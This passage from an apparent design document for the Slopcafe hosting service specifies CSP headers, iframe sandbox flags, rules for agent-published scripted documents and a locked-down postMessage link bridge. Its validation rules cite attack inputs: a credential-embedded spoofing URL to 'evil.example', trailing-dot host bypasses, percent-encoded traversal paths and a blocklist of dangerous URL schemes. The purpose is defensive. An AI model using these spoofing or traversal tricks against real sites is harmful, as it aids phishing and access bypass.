  - adds explicit **`connect-src 'none'`** (decided in Round 9 — blocking
    `fetch()`, `XMLHttpRequest`, `WebSocket`, `EventSource`, and
    `navigator.sendBeacon()` — **not** total exfiltration; see §14 for residual
    channels including `<link rel="preconnect">` and `<link
    rel="dns-prefetch">`);
  - adds `webrtc 'block'` where supported (blocking WebRTC ICE/STUN/DNS
    exfiltration in supporting engines; residual risk on non-supporting engines
    is tracked in §14);
  - **drops `'self'` from `img-src` and `font-src`** (`img-src data:; font-src
    data:`) so scripted versions cannot issue subresource requests back to
    `<docid>.slopcafe.tech`;
  - sets defense-in-depth `sandbox allow-scripts allow-same-origin` on live
    scripted `/raw` (no `allow-popups*`; links route through the viewer bridge
    in §9.2) and `sandbox allow-scripts` (no `allow-same-origin`) by default on
    `/d/:id/v/:n/raw`.
  Static versions **never** receive `script-src` or `allow-same-origin` even in
  multi-origin mode.
- **Additional hardening headers on every content `/raw` response (kept for
  framed defense in depth):**
  Alongside `COMMON_HEADERS` (`Cache-Control: no-store`, `Referrer-Policy:
  no-referrer`, `X-Content-Type-Options: nosniff`, `X-Robots-Tag: noindex`),
  every content-origin `/raw` response emits:
  - `Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=(), bluetooth=(), display-capture=(), publickey-credentials-get=(), browsing-topics=(), picture-in-picture=(), fullscreen=(), autoplay=()`
    (deny-all — prevents a framed scripted doc from prompting for camera,
    microphone, geolocation, or hardware APIs);
  - `Origin-Agent-Cluster: ?1` (hints process/agent-cluster isolation per
    `<docid>.slopcafe.tech` origin rather than sharing across `*.slopcafe.tech`);
  - `Cross-Origin-Resource-Policy: same-origin` (blocks cross-origin subresource
    embedding of `/raw` responses);
  - `X-DNS-Prefetch-Control: off` (belt-and-suspenders against `<link
    rel="dns-prefetch">` DNS exfiltration, §14).
- **App-origin HTML `Cross-Origin-Opener-Policy`:**
  Send `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML pages
  (`/login`, `/authorize`, `/admin/console/*`, `/d/:id/manage`, and the
  document shells) as defense-in-depth isolating browsing context groups from
  any cross-origin window.
- **Subresource `'self'` note:** on static versions, `img-src 'self' data:` and
  `font-src 'self' data:` already carry `data:` (and `style-src 'unsafe-inline'
  data:` supports `<style>` blocks since sanitizer v1.4,
  [`style-support-design.md`](/docs/style-support-design)). On scripted versions,
  `'self'` is dropped (`img-src data:; font-src data:`). If the proposed curated
  font library ([`font-support-design.md`](/docs/font-support-design)) later ships
  `/fonts/*`, those static font routes would either also be exposed on the
  content origins (or a dedicated static origin) and explicitly allowlisted in
  `font-src`.

`COMMON_HEADERS` (`Cache-Control: no-store`, `Referrer-Policy: no-referrer`,
`X-Content-Type-Options: nosniff`, `X-Robots-Tag: noindex`) remain on every
`/raw` response so `?t=` tokens never leak via `Referer` and revocations take
effect immediately. In single-domain mode both framing directives collapse back
to `'self'` and nothing changes.

## 9. The JS-support gate, agent publishing & viewer link/fragment bridges

### 9.1 Sandbox flags, per-version profile & agent-open scripted publishing (decided in Round 6)

Today's static `SANDBOX` (`src/serve-policy.ts`) is:

```ts
export const SANDBOX = "allow-popups allow-popups-to-escape-sandbox";
```

Static versions keep this exact sandbox even on `<docid>.slopcafe.tech`: no
`allow-scripts`, no `allow-same-origin`, no `allow-top-navigation*`.

When scripts are enabled for a served version (rung 3 on, served version's
`script_profile === "scripted"`):

- **Use `sandbox="allow-scripts allow-same-origin"` — enforced in BOTH the
  iframe attribute AND the response HTTP CSP `sandbox` directive.**
  **Why combining `allow-scripts` + `allow-same-origin` is safe here (and ONLY
  here):**
  Standard browser security advice warns *"never combine `allow-scripts` and
  `allow-same-origin` — the embedded document can remove its own `sandbox`
  attribute."* That warning is specifically about **same-origin embedding**
  (where the iframe and its parent shell share an origin): removing the
  `sandbox` attribute on the `<iframe>` DOM element requires reaching
  `window.frameElement` or `window.parent.document`, which the browser's
  Same-Origin Policy allows **only** when iframe and parent are same-origin.
  Under Slopcafe's per-document origin architecture, **three invariants hold
  simultaneously**:
  1. **Cross-site from the embedder (`slopcafe.com`):** The iframe origin is
     `https://<docid>.slopcafe.tech` and the parent shell is
     `https://slopcafe.com`. Because they are cross-origin (and distinct
     registrable domains), `window.frameElement` returns `null` and
     `window.parent.document` throws `SecurityError`. The scripted document
     **cannot** access the shell DOM or strip its own `sandbox` attribute.
  2. **Unique to this single document:** `<docid>` is a keyed one-way HMAC
     label (`docOriginLabel`, 128 bits) of this document's `public_id`, and
     `withContentOrigin` + `contentHandler` refuse to serve any other document
     on this host (`timingSafeEqual(hostLabel, docOriginLabel(id,
     ORIGIN_LABEL_KEY))`). No other document shares its origin, DOM,
     `localStorage`, or `IndexedDB`.
  3. **Holds zero app credentials:** `awh_session` and `awh_csrf` are host-only
     cookies on `slopcafe.com` and structurally cannot cross to
     `*.slopcafe.tech`. There are no ambient operator or agent credentials on
     the document's origin.
  *Corollary:* **`allow-scripts allow-same-origin` must NEVER be emitted in
  single-domain mode** (where the iframe would be same-origin with
  `slopcafe.com` — the config ladder in §5 makes rung 3 impossible without
  `CONTENT_ORIGIN` set and verified distinct from `APP_ORIGIN`).
- **Still NO `allow-popups` on scripted frames (and no modals, forms, or
  top-navigation); links route through the viewer (§9.2):**
  `src/serve-policy.ts` justifies `allow-popups allow-popups-to-escape-sandbox`
  on static frames on the ground that *"no `allow-scripts` ⇒ no programmatic
  `window.open`; the ONLY way to spawn a popup is a real user click on an
  anchor."* That justification breaks the moment `allow-scripts` turns on:
  `rel="noopener noreferrer"` is injected by the sanitizer on `<a>` anchors
  **only** (`sanitizer/src/lib.rs`), **not** on a script's `window.open()`.
  Under `allow-scripts allow-popups allow-popups-to-escape-sandbox`, a script's
  `window.open()` retains a `WindowProxy` handle to the unsandboxed popup and
  can re-navigate it later, or exfiltrate typed `<input>` values in a popup URL
  on the next click. Therefore, scripted frames get
  **`sandbox="allow-scripts allow-same-origin"` only** — omitting:
  - `allow-popups` and `allow-popups-to-escape-sandbox` (no `window.open()` or
    frame-initiated popup tabs; clickable links route safely through the
    `slopcafe.com` viewer bridge instead — §9.2),
  - `allow-top-navigation` / `allow-top-navigation-by-user-activation` (cannot
    hijack the `slopcafe.com` shell),
  - `allow-modals` (no `alert`/`confirm`/`prompt` DoS),
  - `allow-forms` (blocks HTML `<form>` submission navigation, belt-and-suspenders
    with `form-action 'none'` — **note:** client-side interactive tools like a
    damage calculator using `<input>`, `<select>`, `<textarea>`, `<button>`, and
    `addEventListener` do **not** need `allow-forms`),
  - `allow-downloads`, `allow-pointer-lock`, `allow-orientation-lock`,
    `allow-presentation`.
  Paired with `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML
  (`/login`, `/authorize`, `/admin/console/*`, `/d/:id/manage`, shells) and a
  **strengthened visible "Scripted document" badge** in the viewer chrome
  (below).
- **Strengthened visible "Scripted document" badge in the viewer (`src/serve-shell.ts`, `src/serve-retired-slug.ts`):**
  Because any authenticated agent may now publish scripted documents — including
  ones rendering arbitrary UI under the `https://slopcafe.com` address bar — the
  viewer chrome must make script execution unmistakable to **every** viewer
  (anonymous and operator alike, never operator-only like the visibility badge):
  - Render a high-contrast **"Scripted document"** pill/badge in the shell
    toolbar `.bar` (or a slim dedicated indicator strip directly above the
    `<iframe>`, strictly outside the iframe's DOM so the document can never
    hide, cover, or forge it) whenever the served version's `script_profile ===
    "scripted"` and rung 3 is active.
  - **Version-author attribution (NOT `documents.created_by`) & escaping:**
    Include clear visual distinction from ordinary metadata (accent color +
    icon/label **`Scripted document`**) plus concise containment context naming
    the **served version's author** (from `versions.author_kind` /
    `versions.author_id` joined to `agents.name`: `"operator"`, the writing
    agent's name, `"[deleted agent]"`, or `"[unknown author]"` for pre-0013
    rows — **never** stale `documents.created_by`, which may name an agent who
    never touched the live bytes), e.g. *"Runs sandboxed interactive code
    authored by `<served-version-author>`, kept apart from Slopcafe and other
    documents. Never enter passwords."* (As built: the strip no longer says
    "no network", because Chromium does not honor `webrtc 'block'`; see §14.) Always apply display normalization and `escapeHtml()` to
    the author name before interpolation, and surface the per-origin **"Reset
    saved state"** action in the kebab menu (§10.1).
  - **Visual hierarchy (agent-controlled title subordinate):** The document
    title beside the badge is agent-controlled; keep it visually subordinate
    (smaller/muted, separated from the badge) so a crafted title cannot
    overshadow or mimic the platform's `"Scripted document"` warning.
  - **All scripted entry surfaces covered:** Render the badge on **every**
    scripted viewer surface:
    1. Live shells (`/d/:id`, `/s/:slug`, `renderShell`),
    2. Homepage (`GET /`, `serveHomepage`) — because `/` is normally
       toolbar-less, if `HOMEPAGE_PUBLIC_ID` ever resolves to a scripted
       version, `serveHomepage` must still render the slim "Scripted document"
       indicator bar above the iframe so no scripted document can ever appear
       unbadged under `https://slopcafe.com`,
    3. Historical/draft version shell (`/d/:id/v/:n`, `renderVersionShell`) —
       showing the `"Scripted document"` badge with the historical version's
       author (plus noting that `/v/:n` runs opaque/isolated from live storage),
    4. Retired-slug redirect interstitial (`redirectInterstitial` in
       `src/serve-retired-slug.ts`) — when the redirect target's served version
       is scripted, display a visible `"Scripted document"` warning on the
       click-through card before the viewer clicks **Continue →**.
- **Promotion & visibility-flip transparency (`src/manage.ts`, `src/console.ts`,
  `src/document-lifecycle.ts`, `src/contract.ts` — closing the blind promotion
  gate):**
  With write-time operator opt-in dropped in Round 6, **"anonymous readers only
  see what the operator promoted"** (`documents.published_ver`, GitHub issue
  #43) carries the entire public-web safety boundary. That gate must never be
  blind to whether a version executes JavaScript:
  - **API & listing schemas (PR 3):** Add `script_profile: "static" |
    "scripted"` to `VersionListingSchema` (`GET /admin/documents/:id/versions`,
    `read_document include_history:true`), and add `current_script_profile:
    "static" | "scripted" | null` and `published_script_profile: "static" |
    "scripted" | null` to `DocumentListingSchema` (automatically propagating to
    `GET /admin/documents`, `GET /d`, `GET /admin/documents/:id`, `SearchHit`,
    `PackDocument`, backlinks, and MCP list/search/pack tools; `null` matches
    existing `current_size` / `published_source_sha256` nullability).
  - **Manage page version history & Publish (`src/manage.ts`, PR 4a):**
    Add a **Profile** column to `renderVersionHistory` rendering a distinct
    amber `scripted` badge (vs. muted `static`) on every version row. On any
    scripted row, style and label the action button explicitly as **`Publish
    scripted`** (rather than plain `Publish`) and render an amber
    `.notice.warn` banner above the version table whenever `current_ver` (or a
    pending newer version) is scripted on a public document, explicitly stating
    that publishing it runs sandboxed JavaScript for every anonymous visitor.
  - **Private→public visibility flip interaction with scripted versions
    (`src/document-lifecycle.ts`, `src/manage.ts`, `src/contract.ts`, PR 4a):**
    Today `setDocumentVisibilityCore` runs `published_ver =
    coalesce(published_ver, current_ver)` on `private → public` so a private
    doc with no staged `published_ver` goes public in one click. For a scripted
    `current_ver` written by an agent, silent `coalesce` would publish
    unreviewed JavaScript to anonymous readers in one click:
    1. **Static target (`coalesce(published_ver, current_ver)` is `static`):**
       Keep existing one-click `coalesce` behavior completely unchanged (zero
       added friction for static documents).
    2. **Unstaged scripted `current_ver` (`published_ver IS NULL` and
       `current_ver` is `scripted`):** **Refuse silent `coalesce`** —
       `setDocumentVisibilityCore` returns **`409 scripted_version_requires_promote`**
       (added to `ErrorCodeSchema` in `src/contract.ts` and the `409` response
       variant in `src/openapi.ts` in PR 4a), requiring the operator to
       explicitly promote a version first (either promoting `vN` via the
       amber-warned `Publish scripted` button after reviewing it, or staging an
       earlier static version). In `src/manage.ts`, the Visibility section
       replaces the one-click flip with an amber `.notice.warn` naming **`vN
       (scripted)`** and directing the operator to Version history below.
       *(Decided in Round 8 — Kyle: "Explicit is fine for now. We can always
       change it later if it becomes a hassle in real-world usage." Possible
       later relaxation: allow one-click `coalesce` with an amber warning and
       required explicit confirmation checkbox/flag if explicit promotion
       becomes a hassle in real-world usage.)*
    3. **Explicitly staged scripted `published_ver` (`published_ver` is set and
       scripted):** Even after explicit staging, `src/manage.ts` renders a
       prominent amber `.notice.warn` immediately above the Visibility form
       (reusing `.notice.warn` from `staleStage`, composing both warnings if
       both apply) stating that making this document public will serve
       **`vN (scripted)`** with sandboxed JavaScript to anonymous readers, and
       labels the submit button **`Make public (scripted vN)`**.
  - **Operator console & review queue (`src/console.ts`, `src/document-query.ts`,
    `src/pagination.ts`, PR 4a):**
    Display a clear amber `scripted` badge per row on `/admin/console/documents`
    (list rows, search rows, and the Review Queue preset
    `visibility=public&publication=pending`, distinguishing when published is
    static vs. pending current is scripted), and add a **Profile** `<select
    name="script_profile">` filter (`any`, `static`, `scripted`) supported by
    `parseHttpListParams` / `listDocumentsCore` and preserved across pagination
    by `buildNextHref`.
- **Per-version script profile & agent-open publishing (decided in Round 6):**
  Because `H` is sanitized at **write time per version** (`src/document-write.ts`),
  storing a mutable `documents.allow_scripts` boolean breaks down: flipping the
  flag after a write does nothing useful (stored `H` was already stripped
  off→on, or remains script-bearing on→off), `published_ver` and `current_ver`
  can differ in profile, and both `POST /admin/restore` (`src/backup.ts`) and
  the identical-write no-op collapse (`updateDocumentCore`) key on the
  write-time sanitize step. Instead:
  - Record the profile on **`versions`** (e.g., `versions.script_profile TEXT
    NOT NULL DEFAULT 'static' CHECK (script_profile IN ('static', 'scripted'))`,
    paralleling `versions.source_format` from migration `0003`).
  - Derive the iframe `sandbox` attribute and `RAW_CSP` (both in the shells and
    on `/raw` + `/v/:n/raw`) from the **served version's** profile
    (`v.script_profile` via `SERVED_VER_SQL` for live renders, and `version_no
    = ?` for `/v/:n`). Least privilege: static versions keep static `SANDBOX`
    and scriptless `RAW_CSP` even on `<docid>.slopcafe.tech` when rung 3 is on,
    and a historical or promoted static version stays static even if a newer
    draft is scripted.
  - Treat changing a document's profile as a **content write** (minting a new
    version re-sanitized from source `S` through the target profile).
  - Include `script_profile` in `updateDocumentCore`'s **identical-write no-op
    collapse key** (alongside `source_sha256`, `sanitizer_v`, `source_format`,
    title, description, tags, slug), so re-pushing identical source `S` under a
    different profile writes a new version rather than collapsing.
  - **Omit-inheritance on update & edit; version-N profile on restore (Round 9):**
    - On **create** (`POST /d`, `POST /admin/documents`, MCP `publish_document`):
      an omitted `script_profile` defaults to **`"static"`**.
    - On **update** (`PUT /d/:id`, `PUT /admin/documents/:id`, MCP
      `update_document`) and **edit** (`editDocumentCore` / MCP `edit_document`):
      an omitted `script_profile` **inherits `current_ver`'s `script_profile`**
      (matching `X-Doc-Title`/`X-Doc-Description` per-version inheritance and
      `editDocumentCore`'s `source_format` preservation — preventing an ordinary
      content edit from silently stripping a scripted document back to static).
      Passing an explicit `"static"` or `"scripted"` switches the profile and
      writes a new version.
    - On **restore** (`restoreVersionCore` via `POST /admin/documents/:id/restore`
      or Manage Restore): restoring version `N` uses **version `N`'s own
      `script_profile`** (`src.script_profile`, mirroring `src.source_format`),
      not `current_ver`'s profile.
    - **HTTP headers (`src/metadata.ts`, `src/serve.ts`, `src/cors.ts`):**
      - Write request header on `POST /d` and `PUT /d/:id` (PR 4b):
        **`X-Doc-Script-Profile: static | scripted`** (added to
        `CORS_ALLOWED_REQUEST_HEADERS` in `src/cors.ts`; invalid value → `400
        bad_request`).
      - Read response header carrying the **served version's** profile (PR 3):
        **`X-Script-Profile: static | scripted`** on app-origin Bearer `/raw`,
        `/d/:id`, `/s/:slug`, `/d/:id/source`, and `304` responses (added to
        `CORS_EXPOSED_RESPONSE_HEADERS` in `src/cors.ts`).
      - Credentialed writer-preflight response header carrying
        **`current_ver`'s** profile (PR 3): **`X-Doc-Current-Script-Profile:
        static | scripted`** (exact sibling of `X-Doc-Current-Version` in
        `src/serve.ts`, emitted on `200` and `304` for authenticated principals
        only — never emitted on anonymous or content-origin responses — and
        added to `CORS_EXPOSED_RESPONSE_HEADERS` in `src/cors.ts`, so a writer
        preflighting `PUT /d/:id` on a public doc where `current_ver` differs
        from `published_ver` knows what profile an omitted `X-Doc-Script-Profile`
        will inherit).
  - **Who may publish scripted versions & born-private rule (Round 6, tightened
    Round 9): ANY authenticated agent (PR 4b) or operator (PR 4a).**
    Operator-only scripted opt-in is **dropped**. Once rung 3
    (`ALLOW_DOCUMENT_SCRIPTS=true`, gated on rung 2 `CONTENT_ORIGIN`) is
    enabled, the operator (`POST /admin/documents`, `PUT /admin/documents/:id`
    in PR 4a) and any authenticated agent (`POST /d` / `PUT /d/:id` via
    `X-Doc-Script-Profile`, or MCP `publish_document` / `update_document` via
    `script_profile` in PR 4b after the Flutter audit) may write scripted
    versions. **Rule (birth-visibility invariant — Round 9):** an
    **agent-authored scripted publish (`author.kind === "agent"`,
    `script_profile === "scripted"`) is ALWAYS born `private` with
    `published_ver = NULL`, whatever `DEFAULT_DOCUMENT_VISIBILITY` says** — even
    on deployments configured with `DEFAULT_DOCUMENT_VISIBILITY="public"`, an
    agent can never birth a public scripted v1 without explicit operator
    promotion + visibility flip. (Operator-authored `POST /admin/documents` may
    still pass explicit `visibility: "public"` or follow
    `DEFAULT_DOCUMENT_VISIBILITY`, and static agent publishes continue to honor
    `DEFAULT_DOCUMENT_VISIBILITY`.) When `ALLOW_DOCUMENT_SCRIPTS` is false (or
    in single-domain mode), scripted writes are rejected at the write door
    **and** any previously stored scripted versions degrade fail-safe to static
    at render time (preserving an instant deployment-wide kill switch).
    `visibility` and `promote` (`published_ver`, GitHub issue #43) remain
    strictly **operator-only**, so an agent can publish a scripted private doc
    or push a scripted draft version onto a public doc, but anonymous open-web
    readers still see only the operator-promoted `published_ver`. Every scripted
    publish / profile change emits an `audit_events` row recording the actor
    (agent or operator).
- **Re-check of every place where operator-only gating used to be load-bearing
  (and what replaces it, if anything):**

  | Former reliance on operator-only gating | What replaces it now (Round 6) | Residual posture |
  |---|---|---|
  | **Domain-wide cookie bombing (`Domain=slopcafe.tech` >128 KB)** (§11.1) | **Nothing at Cloudflare's edge** (128 KB header cap fires before Transform Rules & Workers; PSL is unavailable for SOLO). Note that because private docs render `current_ver`, the **operator's own browser** now runs every agent's unreviewed script with `allow-same-origin`. Hard cross-site isolation keeps `slopcafe.com` login/API completely unaffected; opportunistic `Clear-Site-Data: "cookies"` auto-heals sub-128 KB cookies; manual `slopcafe.tech` cookie clearing is the guaranteed recovery fallback (linked from the shell's `"Document not loading?"` help entry); the server-prepended `Document.prototype.cookie` / `window.cookieStore` freeze prelude prevents accidental LLM cookie writes (bypassable via `about:blank` iframes). *(Decided in Round 8 under Option A: `allow-same-origin` applies to every live scripted version, including unpromoted private `current_ver` and promoted public `published_ver`, so unpromoted agent scripts get storage and the link bridge immediately.)* | **Accepted residual risk** (cookie-jar nuisance from any document; Option A decided in Round 8). |
  | **CPU-burning / main-thread-locking scripts** | **Nothing in the browser sandbox can cap JS CPU or infinite loops.** `worker-src 'none'` + `child-src 'none'` prevent spawning background Web Workers / Service Workers (limiting burn to the iframe's single event loop), and `Origin-Agent-Cluster: ?1` hints separate process/agent-cluster isolation from `slopcafe.com` and sibling docs. Recovery is closing the tab and revoking/updating the doc. | **Accepted residual risk** (uncappable by sandbox). |
  | **Fake UI / fake login box under the `slopcafe.com` address bar** | **Containment + chrome + link-bridge transparency:** no network (`connect-src 'none'`, `webrtc 'block'`, `data:`-only `img-src`/`font-src`, `worker-src 'none'`, `frame-src 'none'`), no HTML forms (`allow-forms` omitted + `form-action 'none'`), no popups or self-navigation (`allow-popups` omitted + exact `SHELL_CSP` `frame-src`), **strengthened visible "Scripted document" badge** naming the served version's author (title subordinate; shown on all shells including `/`, `/v/:n`, and retired-slug redirect interstitials), and the viewer link bridge's **mandatory `"Leaving Slopcafe for <parsed.host>"`** click-to-open confirmation bar preventing silent URL-query exfiltration on click (decided in Round 8, §9.2). | **Accepted residual risk**, contained by no network, no forms, badge, and mandatory link-bridge confirmation. |
  | **Draft corruption of live `localStorage` / `IndexedDB`** | **Opaque draft previews by default:** `/d/:id/v/:n` omits `allow-same-origin` (`sandbox="allow-scripts"`) so an agent-pushed scripted draft cannot read or mutate the live published version's storage when previewed, backed by the per-origin `Clear-Site-Data: "storage"` reset lever (§10.1). | Closed for draft previews; recoverable for live docs. |
  | **Anonymous open-web exposure on public docs** | **Unchanged — still operator-only, now with full profile visibility & born-private guard:** `visibility` and `promote` (`documents.published_ver`, GitHub issue #43) are NOT relaxed; **agent-authored scripted publishes are always born `private` (`published_ver = NULL`) whatever `DEFAULT_DOCUMENT_VISIBILITY` says (Round 9)**; `script_profile` is surfaced across `DocumentListing`, `VersionListing`, Manage version history / Publish / visibility flip (with amber `"scripted"` warnings and refusal of silent `coalesce` on unstaged scripted `current_ver` via `409 scripted_version_requires_promote` — explicit promotion required, static docs keep one-click `coalesce`, decided in Round 8), and the Console / review queue with a profile filter. | Preserved intact and no longer blind. |
  | **Downstream `H` consumers (`view_document` `#doc-fallback`, Flutter mobile app, Bearer REST)** | **Mandatory pre-PR-4a/4b guardrails:** PR 3 lands `script_profile` on every `H` envelope, `X-Script-Profile` & `X-Doc-Current-Script-Profile` (exposed in `CORS_EXPOSED_RESPONSE_HEADERS`) + bare CSP `sandbox` on app-origin Bearer responses, and `view_document` metadata-card degradation before any write door opens; the Flutter mobile app renderer audit is a hard gate before PR 4b opens agent HTTP/MCP doors (§11.2–§11.3). | Hard engineering prerequisites. |
  | **Incident response & kill switch** | `ALLOW_DOCUMENT_SCRIPTS=false` immediately blocks new scripted writes and degrades existing scripted renders back to static; per-document `DELETE /d/:id` revokes immediately; `audit_events` attributes every scripted publish to its agent/operator. | Operational containment. |

- **Authoring/sanitizer layer (issue #3 — decided in Round 9):** widening the
  Rust/WASM sanitizer allowlist for scripted versions — inline `<script>` only
  (no `type="module"`, no `eval`, no `wasm`), plus the six interactive elements
  `<button>`, `<input>`, `<select>` (with `<option>`/`<optgroup>` children),
  `<textarea>`, `<canvas>`, and `<dialog>`, while keeping `on*=` attributes
  stripped and `<form>` out — is a separate profile (`sanitize_scripted`) with
  its **own** version stamp **`ammonia-scripted-v1.0`** (stored in
  `versions.sanitizer_v`) rather than bumping the static `sanitizer_version()`
  (**`ammonia-v1.8`**). Keeping static `sanitize()` and static
  `sanitizer_version()` unchanged avoids triggering one spurious new version on
  every existing static document's next identical re-push.

### 9.2 Viewer-routed links for scripted documents (`postMessage` bridge — decided in Round 6, hardened Round 7, confirmed Round 8)

Scripted frames **keep `allow-popups` and `allow-popups-to-escape-sandbox` OFF**
(never giving untrusted scripts a `WindowProxy` handle or unchecked
`window.open()`). Instead, outbound and cross-document links in scripted
documents route through a tightly locked-down `postMessage` bridge owned by the
`slopcafe.com` viewer (`/shell.js` in `src/serve-shell.ts`), **removing the
earlier "no working clickable links in v1" limitation**.

#### Static documents: decision NOT to use the viewer link path

**Decision: static documents do NOT use the `postMessage` link bridge.** Even
though every document is now framed inside `slopcafe.com`, static versions stay
strictly scriptless (`sandbox="allow-popups allow-popups-to-escape-sandbox"`,
opaque origin `null`, `default-src 'none'` with zero `script-src`) and keep
their existing native `<a target="_blank" rel="noopener noreferrer">` link path
(paired with §4.2's syntactic `302` redirects for relative `/s/*`, `/d/*`,
`/docs/*` links).

**Why:**
1. A static document cannot send `postMessage` without executing JavaScript;
   routing static links through the bridge would require granting `allow-scripts`
   (and injecting JS) into 100% of the static corpus, needlessly expanding the
   script/CSP attack surface for zero security gain.
2. Static native links are already safe by construction (`no allow-scripts` ⇒
   only a real user click on an anchor can open a tab, and `sanitizer/src/lib.rs`
   enforces `rel="noopener noreferrer"` on every `target="_blank"` anchor).
3. Native anchors preserve standard browser affordances (hover URL preview in
   the status bar, middle-click, Cmd/Ctrl-click, right-click "Copy link"), work
   even with `/shell.js` blocked or JS disabled, and keep single-domain mode
   byte-identical.

#### Message schema (`ns: "slopcafe.viewer"`, `v: 1`)

Every message in both directions is a JSON-serializable plain object carrying
fixed namespace `ns: "slopcafe.viewer"` and integer version `v: 1`. Unknown
namespaces, versions, message types, or malformed payloads are silently dropped
without side effects.

**Viewer (`slopcafe.com`) → Frame (`https://<docid>.slopcafe.tech`):**

```ts
// Sent on iframe `load` AND immediately in reply to `doc:ready`.
// Always sent with exact targetOrigin = expectedDocOrigin (NEVER "*").
type ViewerHello = {
  ns: "slopcafe.viewer";
  v: 1;
  type: "viewer:hello";
  capabilities: {
    openLink: true;
    fragmentSync: boolean; // true when optional fragment bridge (§9.3) is enabled
  };
  fragment: string;        // validated initial viewer location.hash (e.g. "#section-2" or "")
};

// Sent in reply to `doc:open-link` (exact targetOrigin = expectedDocOrigin).
type ViewerOpenLinkResult = {
  ns: "slopcafe.viewer";
  v: 1;
  type: "viewer:open-link-result";
  reqId?: string;          // echoed verbatim only if valid ASCII string <= 64 chars
  ok: boolean;
  reason?:
    | "invalid_url"
    | "scheme_disallowed"
    | "host_disallowed"
    | "path_disallowed"
    | "no_user_activation"
    | "rate_limited"
    | "busy"
    | "cancelled"
    | "timeout"
    | "blocked";
};
```

**Frame (`https://<docid>.slopcafe.tech`) → Viewer (`slopcafe.com`):**

```ts
// Feature-discovery ping to eliminate load-order races with `iframe.load`.
type DocReady = {
  ns: "slopcafe.viewer";
  v: 1;
  type: "doc:ready";
};

// Request that the viewer present a link-open bar for an https: URL.
type DocOpenLink = {
  ns: "slopcafe.viewer";
  v: 1;
  type: "doc:open-link";
  url: string;             // absolute https: URL (<= 512 chars for external hosts; <= 2048 chars pre-parse cap)
  reqId?: string;          // optional caller correlation id, /^[A-Za-z0-9_-]{1,64}$/
};
```

*(Fragment-bridge messages `doc:set-fragment` and `viewer:set-fragment` share
the same `ns: "slopcafe.viewer"`, `v: 1` envelope and are specified in §9.3.)*

#### Viewer-side validation & security invariants (sole trust boundary)

The viewer shell emits the exact expected document origin onto the `<iframe>`
element (e.g., `data-doc-origin="https://<docid>.slopcafe.tech"`, built
server-side from `docOrigin(env, publicId)` — **omitted** on static shells and
on opaque `/d/:id/v/:n` draft previews so the bridge does not even initialize
there). `/shell.js` registers a **single** `window.addEventListener("message",
…)` listener **only when `data-doc-origin` is present** (static shells and
opaque `/v/:n` previews register zero `message` listeners — replacing Round 3's
blanket "shell has no message listener" test pin), and enforces every check in
order:

1. **Exact source & origin check:**
   - `event.source === iframe.contentWindow` (strict reference equality — rejects
     any other window, opener, or nested script-created `about:blank` child
     subframe).
   - `event.origin === expectedDocOrigin` (exact string equality against
     `https://<docid>.slopcafe.tech`; **never** wildcard `"*"`, **never**
     suffix/prefix match, and **never** `"null"` — rejecting messages even if
     the iframe has landed on a failed-navigation error page with opaque origin).
   - *Consequence for `/d/:id/v/:n` draft previews:* Because scripted `/v/:n`
     previews omit `allow-same-origin` by default (§10.1), their origin is
     `"null"`. The viewer refuses to weaken origin validation to `"null"` /
     `"*"`; the bridge stays disabled (no listener registered, fail closed) on
     opaque draft previews.
2. **Strict schema & payload bounds:**
   - Verify `event.data` is a non-null plain object (`typeof d === "object" &&
     !Array.isArray(d)`), `d.ns === "slopcafe.viewer"`, `d.v === 1`, and
     `d.type` is an allowed string (`"doc:ready"`, `"doc:open-link"`, or
     `"doc:set-fragment"`).
   - For `doc:open-link`: require `typeof d.url === "string"`, `1 <= d.url.length
     <= 2048` pre-parse (and enforce **`<= 512` characters on `parsed.href` for
     external hosts** in step 3 below — decided in Round 8 to bound
     confirmation-URL data leakage), and reject any
     ASCII control characters (`[\x00-\x1f\x7f]`) or Unicode bidi/invisible
     spoofing characters before parsing. Validate optional `reqId` against
     `/^[A-Za-z0-9_-]{1,64}$/` (drop invalid `reqId`).
3. **URL scheme, credential, host & path validation (`new URL(d.url)` with NO base URL):**
   - **Always use canonical `parsed.href`:** Every downstream check, display,
     and `<a href>` assignment MUST use the serialized `parsed.href` from
     `new URL(d.url)`, **never** the raw `d.url` string.
   - **Scheme:** allow **only `https:`** (`parsed.protocol === "https:"`).
     Reject `http:`, `javascript:`, `data:`, `blob:`, `file:`, `about:`,
     `mailto:`, `tel:`, `vbscript:`, and relative/protocol-relative strings
     (`reason: "scheme_disallowed"` / `"invalid_url"`). *(Local dev exception:
     allow `http://127.0.0.1:…` / `http://localhost:…` ONLY when `APP_ORIGIN`
     itself is loopback in `wrangler dev`, never in production.)*
   - **No embedded credentials:** reject any URL with `parsed.username !== ""`
     or `parsed.password !== ""` (closes `https://slopcafe.com@evil.example/`
     host-spoofing tricks, `reason: "invalid_url"`).
   - **Host shape & trailing-dot hardening (production):**
     - Compute `normHost = parsed.hostname.replace(/\.+$/, "")`.
     - Reject any URL whose `parsed.hostname` ends with a trailing dot (`"."`)
       after normalizing for the content-domain guard below (`reason:
       "host_disallowed"`), preventing `https://<docid>.slopcafe.tech./d/…/raw`
       or `https://evil.example./` bypasses.
     - In production (non-loopback `APP_ORIGIN`), reject **IP literals**
       (IPv4 addresses — which WHATWG `new URL()` canonicalizes to dotted
       quads `/^\d{1,3}(?:\.\d{1,3}){3}$/` — and bracketed IPv6 literals
       `/^\[.*\]$/`), **`localhost` / `*.localhost`**, and **single-label
       hosts** (`!normHost.includes(".")`) with `reason: "host_disallowed"`.
   - **Same-origin `APP_ORIGIN` (`slopcafe.com`) anchored path allowlist:**
     When `parsed.origin === window.location.origin`:
     - Reject any `"%"` character in `parsed.pathname` (blocking percent-encoded
       path/traversal tricks such as `/%6cogout` or `/d/%2e%2e/admin`), require
       `parsed.search === ""`, and if `parsed.hash !== ""` validate it against
       the §9.3 fragment grammar (`/^#[A-Za-z0-9._-]{1,127}$/`).
     - Match `parsed.pathname` strictly against **anchored regexes** for safe
       read-only document/documentation routes only:
       - `/^\/$/`
       - `/^\/d\/[A-Za-z0-9_-]{22}$/` (`PUBLIC_ID_RE`)
       - `/^\/s\/[a-z0-9](?:[a-z0-9_-]{0,62}[a-z0-9])?$/` (`SLUG_RE`)
       - `/^\/docs(?:\/[a-z0-9-]+)?$/`
     - Reject everything else — including `/logout`, `/login`, `/authorize`,
       `/admin/*`, `/d/*/manage`, `/d/*/raw`, `/d/*/v/*/raw`, `/mcp`, `/token`,
